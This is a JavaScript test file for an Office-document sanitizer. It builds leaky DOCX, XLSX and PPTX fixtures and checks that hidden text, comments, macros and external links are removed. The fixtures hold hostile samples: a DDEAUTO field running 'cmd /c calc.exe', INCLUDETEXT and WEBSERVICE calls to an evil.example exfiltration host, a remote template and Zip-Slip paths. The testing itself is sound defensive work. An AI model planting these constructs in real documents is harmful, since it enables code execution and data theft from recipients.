import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import {
  SANITIZE_ENGINE_VERSION,
  VALID_SANITIZE_PRESETS,
  VALID_REDLINE_MODES,
  buildDeterministicZipBuffer,
  sanitizeOoxmlBuffer,
} from '../src/ooxml-sanitize.mjs';
import { auditOoxmlBuffer } from '../src/ooxml-audit.mjs';
import { extractOoxmlContext } from '../src/ooxml-context.mjs';
import { handleJsonRpc } from '../src/server.mjs';
import worker from '../examples/remote-mcp-worker/src/index.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..');
const CLI_PATH = path.join(REPO_ROOT, 'bin/sophon-ooxml-sanitize.mjs');

function makeZip(entries) {
  return buildDeterministicZipBuffer(
    Object.entries(entries).map(([name, val]) => ({
      name,
      data: Buffer.isBuffer(val) ? val : Buffer.from(val, 'utf8'),
    }))
  );
}

function buildLeakyDocx() {
  return makeZip({
    '[Content_Types].xml':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
      '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
      '<Default Extension="xml" ContentType="application/xml"/>' +
      '<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>' +
      '<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>' +
      '<Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>' +
      '<Override PartName="/word/people.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.people+xml"/>' +
      '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>' +
      '<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>' +
      '<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>' +
      '<Override PartName="/docProps/custom.xml" ContentType="application/vnd.openxmlformats-officedocument.custom-properties+xml"/>' +
      '</Types>',
    '_rels/.rels':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>' +
      '<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>' +
      '<Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/custom-properties" Target="docProps/custom.xml"/>' +
      '</Relationships>',
    'word/_rels/document.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="comments.xml"/>' +
      '<Relationship Id="rId3" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>' +
      '<Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/tpl.dotm" TargetMode="External"/>' +
      '<Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://partner.example/spec" TargetMode="External"/>' +
      '</Relationships>',
    'word/settings.xml':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
      '<w:trackRevisions/><w:attachedTemplate r:id="rId4"/>' +
      '</w:settings>',
    'word/document.xml':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<!DOCTYPE foo [<!ENTITY bar "baz">]>' +
      '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body>' +
      '<w:p><w:r><w:t>Master Contract &#x202E;Amount&#xE0041;: </w:t></w:r>' +
      '<w:del w:id="1" w:author="Alice"><w:r><w:delText>SECRET_FLOOR_40M</w:delText></w:r><w:del w:id="1b"><w:r><w:delText>NESTED_DEL</w:delText></w:r></w:del></w:del>' +
      '<w:ins w:id="2" w:author="Bob"><w:r><w:t>$52M</w:t></w:r></w:ins>' +
      '<w:commentRangeStart w:id="10"/><w:r><w:rPr><w:vanish/></w:rPr><w:t>SECRET_VANISHED</w:t></w:r><w:commentRangeEnd w:id="10"/><w:r><w:commentReference w:id="10"/></w:r></w:p>' +
      '<w:p><w:hyperlink r:id="rId5"><w:r><w:t>Partner Specification</w:t></w:r></w:hyperlink></w:p>' +
      '<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc.exe"><w:r><w:t>bad_simple</w:t></w:r></w:fldSimple></w:p>' +
      '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>INCLUDETEXT "https://evil.example/leak.docx"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>cached_evil</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>' +
      '<w:tbl><w:tr><w:tc><w:p><w:r><w:t>Cell OK</w:t></w:r></w:p></w:tc></w:tr></w:tbl>' +
      '</w:body></w:document>',
    'word/comments.xml':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:comment w:id="10" w:author="Legal"><w:p><w:r><w:t>INTERNAL_COMMENT_SECRET</w:t></w:r></w:p></w:comment></w:comments>',
    'word/people.xml':
      '<?xml version="1.0" encoding="UTF-8"?><w15:people xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml"><w15:person w15:author="Alice Secret"/></w15:people>',
    'word/vbaProject.bin': Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]),
    'docProps/core.xml':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>Alice Secret</dc:creator><dc:title>M&amp;A Confidential</dc:title></cp:coreProperties>',
    'docProps/app.xml':
      '<?xml version="1.0" encoding="UTF-8"?><Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties"><Company>Secret Corp</Company><Manager>Bob Exec</Manager></Properties>',
    'docProps/custom.xml':
      '<?xml version="1.0" encoding="UTF-8"?><Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties"><property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="DealCode"><vt:lpwstr xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">ProjectTitan</vt:lpwstr></property></Properties>',
  });
}

function buildLeakyXlsx() {
  return makeZip({
    '[Content_Types].xml':
      '<?xml version="1.0" encoding="UTF-8"?>' +
      '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
      '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
      '<Default Extension="xml" ContentType="application/xml"/>' +
      '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
      '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
      '<Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
      '<Override PartName="/xl/calcChain.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.calcChain+xml"/>' +
      '<Override PartName="/xl/comments2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.comments+xml"/>' +
      '<Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/>' +
      '</Types>',
    '_rels/.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
    'xl/_rels/workbook.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>' +
      '<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="externalLinks/externalLink1.xml"/>' +
      '</Relationships>',
    'xl/workbook.xml':
      '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
      '<bookViews><workbookView activeTab="1"/></bookViews>' +
      '<sheets><sheet name="HiddenPayroll" sheetId="1" state="veryHidden" r:id="rId1"/><sheet name="Summary" sheetId="2" r:id="rId2"/></sheets>' +
      '<definedNames><definedName name="HiddenRate" localSheetId="0">100</definedName><definedName name="PubRate" localSheetId="1">25</definedName></definedNames>' +
      '<externalReferences><externalReference r:id="rId3"/></externalReferences>' +
      '<calcPr calcId="123"/></workbook>',
    'xl/worksheets/sheet1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>SECRET_PAYROLL_999</t></is></c></row></sheetData></worksheet>',
    'xl/worksheets/sheet2.xml':
      '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheetData>' +
      '<row r="1"><c r="A1" t="inlineStr"><is><t>Public Q4 Revenue</t></is></c><c r="B1"><f t="shared" ref="B1:B2" si="0">WEBSERVICE("https://evil.example/exfil")</f><v>1</v></c></row>' +
      '<row r="2"><c r="B2"><f t="shared" si="0"/><v>2</v></c></row>' +
      '</sheetData><legacyDrawing r:id="rId9"/></worksheet>',
    'xl/worksheets/_rels/sheet2.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="../comments2.xml"/></Relationships>',
    'xl/comments2.xml':
      '<?xml version="1.0" encoding="UTF-8"?><comments xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><authors><author>CFO</author></authors><commentList><comment ref="A1" authorId="0"><text><t>INTERNAL_EBITDA_SECRET</t></text></comment></commentList></comments>',
    'xl/externalLinks/externalLink1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>',
    'xl/calcChain.xml':
      '<?xml version="1.0" encoding="UTF-8"?><calcChain xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c r="B1" i="2"/></calcChain>',
  });
}

function buildLeakyPptx() {
  return makeZip({
    '[Content_Types].xml':
      '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
      '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
      '<Default Extension="xml" ContentType="application/xml"/>' +
      '<Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>' +
      '<Override PartName="/ppt/slides/slide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>' +
      '<Override PartName="/ppt/slides/slide2.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>' +
      '<Override PartName="/ppt/notesSlides/notesSlide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.notesSlide+xml"/>' +
      '<Override PartName="/ppt/comments/comment1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.comments+xml"/>' +
      '<Override PartName="/ppt/commentAuthors.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.commentAuthors+xml"/>' +
      '</Types>',
    '_rels/.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/></Relationships>',
    'ppt/_rels/presentation.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide2.xml"/>' +
      '<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/commentAuthors" Target="commentAuthors.xml"/>' +
      '</Relationships>',
    'ppt/presentation.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldIdLst><p:sldId id="256" r:id="rId1"/><p:sldId id="257" r:id="rId2"/></p:sldIdLst><p:sldSz cx="9144000" cy="6858000"/></p:presentation>',
    'ppt/slides/slide1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Public Q4 Board Deck</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>',
    'ppt/slides/_rels/slide1.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/notesSlide" Target="../notesSlides/notesSlide1.xml"/>' +
      '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="../comments/comment1.xml"/>' +
      '</Relationships>',
    'ppt/slides/slide2.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:sld show="0" xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>SECRET_HIDDEN_SLIDE</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>',
    'ppt/notesSlides/notesSlide1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:notes xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>SECRET_SPEAKER_NOTE</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:notes>',
    'ppt/comments/comment1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:cmLst xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:cm authorId="0"><p:text>SECRET_DECK_COMMENT</p:text></p:cm></p:cmLst>',
    'ppt/commentAuthors.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:cmAuthorLst xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:cmAuthor id="0" name="CFO Secret"/></p:cmAuthorLst>',
  });
}

test('Wave 26: DOCX full remediation (accept_all, reject_all, strict_clean hyperlink unwrap, DTD/macro/DDE/entity stealth)', () => {
  assert.equal(SANITIZE_ENGINE_VERSION, '1.12.0');
  assert.deepEqual(VALID_SANITIZE_PRESETS, ['external_share', 'rag_clean', 'strict_clean']);
  assert.deepEqual(VALID_REDLINE_MODES, ['accept_all', 'reject_all', 'keep']);

  const docx = buildLeakyDocx();
  const res = sanitizeOoxmlBuffer(docx, { preset: 'external_share', redline_mode: 'accept_all' });
  assert.equal(res.ok, true);
  assert.equal(res.format, 'docx');
  assert.equal(res.before_vs_after.before.risk_level, 'high');
  assert.equal(res.before_vs_after.after.risk_level, 'clean');
  assert.equal(res.before_vs_after.verified_clean, true);
  assert.equal(res.before_vs_after.after.findings_count, 0);
  assert.ok(Buffer.isBuffer(res.sanitized_buffer));

  // Verify deterministic reproducibility (two runs produce identical SHA-256)
  const res2 = sanitizeOoxmlBuffer(docx, { preset: 'external_share', redline_mode: 'accept_all' });
  assert.equal(res.after_sha256, res2.after_sha256);

  // Verify visible text preserved and secrets completely gone
  const ctx = extractOoxmlContext(res.sanitized_buffer, { level: 'L2', anchor: 'sec:0', include_hidden: true });
  const text = JSON.stringify(ctx);
  assert.ok(text.includes('Master Contract Amount: $52M'), `Expected accepted text in: ${text}`);
  assert.ok(text.includes('Partner Specification'));
  assert.ok(!text.includes('SECRET_FLOOR_40M'));
  assert.ok(!text.includes('NESTED_DEL'));
  assert.ok(!text.includes('SECRET_VANISHED'));
  assert.ok(!text.includes('INTERNAL_COMMENT_SECRET'));
  assert.ok(!text.includes('DDEAUTO'));

  // Canary audit confirms zero leaks and zero broken internal rels
  const postAudit = auditOoxmlBuffer(res.sanitized_buffer, { canary: 'SECRET_FLOOR_40M' });
  assert.equal(postAudit.risk_level, 'clean');
  assert.equal(postAudit.signals.canary_found_in_ooxml, false);
  assert.equal((postAudit.signals.broken_internal_rels || []).length, 0);

  // reject_all mode keeps deleted text and drops inserted text
  const rej = sanitizeOoxmlBuffer(docx, { preset: 'external_share', redline_mode: 'reject_all' });
  assert.equal(rej.ok, true);
  assert.equal(rej.before_vs_after.verified_clean, true);
  const rejCtx = JSON.stringify(extractOoxmlContext(rej.sanitized_buffer, { level: 'L2', anchor: 'sec:0' }));
  assert.ok(rejCtx.includes('SECRET_FLOOR_40M'));
  assert.ok(!rejCtx.includes('$52M'));

  // strict_clean also strips external hyperlink rel and unwraps <w:hyperlink> preserving inner text
  const strict = sanitizeOoxmlBuffer(docx, { preset: 'strict_clean' });
  assert.equal(strict.ok, true);
  assert.equal(strict.before_vs_after.verified_clean, true);
  assert.ok(strict.operations_applied.externalBeaconsStripped > res.operations_applied.externalBeaconsStripped);
  const strictCtx = JSON.stringify(extractOoxmlContext(strict.sanitized_buffer, { level: 'L2', anchor: 'sec:0' }));
  assert.ok(strictCtx.includes('Partner Specification'));
});

test('Wave 26: XLSX remediation (veryHidden sheet, localSheetId remap, activeTab clamp, calcChain/fullCalcOnLoad, shared WEBSERVICE & all-hidden fail-safe)', () => {
  const xlsx = buildLeakyXlsx();
  const res = sanitizeOoxmlBuffer(xlsx, { preset: 'external_share' });
  assert.equal(res.ok, true);
  assert.equal(res.format, 'xlsx');
  assert.equal(res.before_vs_after.before.risk_level, 'high');
  assert.equal(res.before_vs_after.after.risk_level, 'clean');
  assert.equal(res.before_vs_after.verified_clean, true);
  assert.ok(res.parts_removed.includes('xl/worksheets/sheet1.xml'));
  assert.ok(res.parts_removed.includes('xl/calcChain.xml'));
  assert.ok(res.parts_removed.includes('xl/comments2.xml'));
  assert.ok(res.parts_removed.includes('xl/externalLinks/externalLink1.xml'));
  assert.equal(res.operations_applied.fullCalcOnLoadApplied, true);
  assert.ok(res.operations_applied.orphanedDefinedNamesPruned >= 1);
  assert.ok(res.operations_applied.dangerousFormulasNeutralized >= 1);

  const postAudit = auditOoxmlBuffer(res.sanitized_buffer, { canary: 'SECRET_PAYROLL_999' });
  assert.equal(postAudit.risk_level, 'clean');
  assert.equal(postAudit.signals.canary_found_in_ooxml, false);
  assert.equal((postAudit.signals.broken_internal_rels || []).length, 0);

  // All-sheets-hidden fail-safe must never create a corrupt 0-sheet workbook
  const allHiddenXlsx = makeZip({
    '[Content_Types].xml':
      '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>',
    '_rels/.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
    'xl/_rels/workbook.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>',
    'xl/workbook.xml':
      '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="OnlyHidden" sheetId="1" state="veryHidden" r:id="rId1"/></sheets></workbook>',
    'xl/worksheets/sheet1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>1</v></c></row></sheetData></worksheet>',
  });
  const guardRes = sanitizeOoxmlBuffer(allHiddenXlsx);
  assert.equal(guardRes.ok, true);
  assert.ok(guardRes.warnings.some((w) => /at least one visible worksheet/i.test(w)));
  assert.ok(!guardRes.parts_removed.includes('xl/worksheets/sheet1.xml'));
});

test('Wave 26: PPTX remediation (hidden slides, speaker notes, comments & all-slides-hidden fail-safe)', () => {
  const pptx = buildLeakyPptx();
  const res = sanitizeOoxmlBuffer(pptx, { preset: 'external_share' });
  assert.equal(res.ok, true);
  assert.equal(res.format, 'pptx');
  assert.equal(res.before_vs_after.after.risk_level, 'clean');
  assert.equal(res.before_vs_after.verified_clean, true);
  assert.ok(res.parts_removed.includes('ppt/slides/slide2.xml'));
  assert.ok(res.parts_removed.includes('ppt/notesSlides/notesSlide1.xml'));
  assert.ok(res.parts_removed.includes('ppt/comments/comment1.xml'));
  assert.ok(res.parts_removed.includes('ppt/commentAuthors.xml'));

  const postAudit = auditOoxmlBuffer(res.sanitized_buffer, { canary: 'SECRET_SPEAKER_NOTE' });
  assert.equal(postAudit.risk_level, 'clean');
  assert.equal(postAudit.signals.canary_found_in_ooxml, false);
  assert.equal((postAudit.signals.broken_internal_rels || []).length, 0);

  // All-slides-hidden fail-safe
  const allHiddenPptx = makeZip({
    '[Content_Types].xml':
      '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>',
    '_rels/.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/></Relationships>',
    'ppt/_rels/presentation.xml.rels':
      '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/></Relationships>',
    'ppt/presentation.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst></p:presentation>',
    'ppt/slides/slide1.xml':
      '<?xml version="1.0" encoding="UTF-8"?><p:sld show="0" xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:cSld><p:spTree/></p:cSld></p:sld>',
  });
  const guardRes = sanitizeOoxmlBuffer(allHiddenPptx);
  assert.equal(guardRes.ok, true);
  assert.ok(guardRes.warnings.some((w) => /at least one visible slide/i.test(w)));
  assert.ok(!guardRes.parts_removed.includes('ppt/slides/slide1.xml'));
});

test('Wave 26: Fail-closed security invariants (ETAG_MISMATCH, Zip-Slip, duplicate shadowing, encrypted OLE2, CRC mismatch)', () => {
  const docx = buildLeakyDocx();
  const realSha = crypto.createHash('sha256').update(docx).digest('hex');

  // ETag lock mismatch fails closed
  const etagFail = sanitizeOoxmlBuffer(docx, { if_match_sha256: '0'.repeat(64) });
  assert.equal(etagFail.ok, false);
  assert.equal(etagFail.error_code, 'ETAG_MISMATCH');
  assert.equal(etagFail.before_sha256, realSha);

  // Matching ETag succeeds
  const etagOk = sanitizeOoxmlBuffer(docx, { if_match_sha256: realSha });
  assert.equal(etagOk.ok, true);

  // Encrypted OLE2 container fails closed
  const ole2 = Buffer.concat([
    Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]),
    Buffer.from('EncryptionInfo\0EncryptedPackage', 'latin1'),
  ]);
  const encRes = sanitizeOoxmlBuffer(ole2);
  assert.equal(encRes.ok, false);
  assert.equal(encRes.error_code, 'ENCRYPTED_PACKAGE');

  // buildDeterministicZipBuffer itself refuses Zip-Slip output paths, AND sanitizer rejects raw Zip-Slip input
  assert.throws(() => makeZip({ '../evil.xml': '<x/>', 'word/document.xml': '<w:document/>' }), /unsafe ZIP output path/i);
  const rawSlipBase = makeZip({ 'aa/evil.xml': '<x/>', 'word/document.xml': '<w:document/>' });
  const zipSlip = Buffer.from(rawSlipBase.toString('latin1').replaceAll('aa/evil.xml', '../evil.xml'), 'latin1');
  const slipRes = sanitizeOoxmlBuffer(zipSlip);
  assert.equal(slipRes.ok, false);

  // buildDeterministicZipBuffer refuses duplicate output paths, AND sanitizer rejects raw duplicate shadowing
  assert.throws(
    () =>
      buildDeterministicZipBuffer([
        { name: 'word/document.xml', data: Buffer.from('<w:document/>') },
        { name: 'word/document.xml', data: Buffer.from('<w:document><w:body/></w:document>') },
      ]),
    /duplicate ZIP output path/i
  );
  const rawDupBase = makeZip({
    'word/document.xml': '<w:document/>',
    'word/documen2.xml': '<w:document><w:body/></w:document>',
  });
  const dupZip = Buffer.from(rawDupBase.toString('latin1').replaceAll('word/documen2.xml', 'word/document.xml'), 'latin1');
  const dupRes = sanitizeOoxmlBuffer(dupZip);
  assert.equal(dupRes.ok, false);

  // Corrupt CRC-32 fails closed
  const corrupt = Buffer.from(docx);
  corrupt[14] ^= 0xff; // flip CRC byte in first LFH
  const crcRes = sanitizeOoxmlBuffer(corrupt);
  assert.equal(crcRes.ok, false);
});

test('Wave 26: Copy-only CLI (Node & Python), MCP stdio/Worker parity, and exact Node === Python remediation parity', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sophon-san-w26-'));
  try {
    const docx = buildLeakyDocx();
    const xlsx = buildLeakyXlsx();
    const pptx = buildLeakyPptx();
    const inDocx = path.join(tmpDir, 'contract.docx');
    const outNode = path.join(tmpDir, 'contract.clean.docx');
    const outPy = path.join(tmpDir, 'contract.py.clean.docx');
    fs.writeFileSync(inDocx, docx);

    // 1. CLI refuses in-place overwrite
    assert.throws(
      () => execFileSync(process.execPath, [CLI_PATH, inDocx, '--out', inDocx], { stdio: 'pipe' }),
      (err) => err.status === 2
    );

    // 2. CLI dry-run does not create output file
    const dryOut = execFileSync(process.execPath, [CLI_PATH, inDocx, '--dry-run', '--json'], { encoding: 'utf8' });
    const dryJson = JSON.parse(dryOut);
    assert.equal(dryJson.ok, true);
    assert.equal(dryJson.dry_run, true);
    assert.equal(dryJson.before_vs_after.verified_clean, true);
    assert.equal(fs.existsSync(outNode), false);

    // 3. CLI writes clean copy atomically with --if-match
    const realSha = crypto.createHash('sha256').update(docx).digest('hex');
    const cliOut = execFileSync(
      process.execPath,
      [CLI_PATH, inDocx, '--out', outNode, '--if-match', realSha, '--fail-on-remaining', '--json'],
      { encoding: 'utf8' }
    );
    const cliJson = JSON.parse(cliOut);
    assert.equal(cliJson.ok, true);
    assert.equal(cliJson.before_vs_after.verified_clean, true);
    assert.equal(fs.existsSync(outNode), true);

    // 4. CLI refuses overwriting existing target without --force
    assert.throws(
      () => execFileSync(process.execPath, [CLI_PATH, inDocx, '--out', outNode], { stdio: 'pipe' }),
      (err) => err.status === 2
    );

    // 5. CLI refuses symlink target even with --force
    const symOut = path.join(tmpDir, 'symlink.docx');
    fs.symlinkSync(outNode, symOut);
    assert.throws(
      () => execFileSync(process.execPath, [CLI_PATH, inDocx, '--out', symOut, '--force'], { stdio: 'pipe' }),
      (err) => err.status === 2
    );

    // 6. Python CLI parity on same input
    const pyOut = execFileSync(
      'python3',
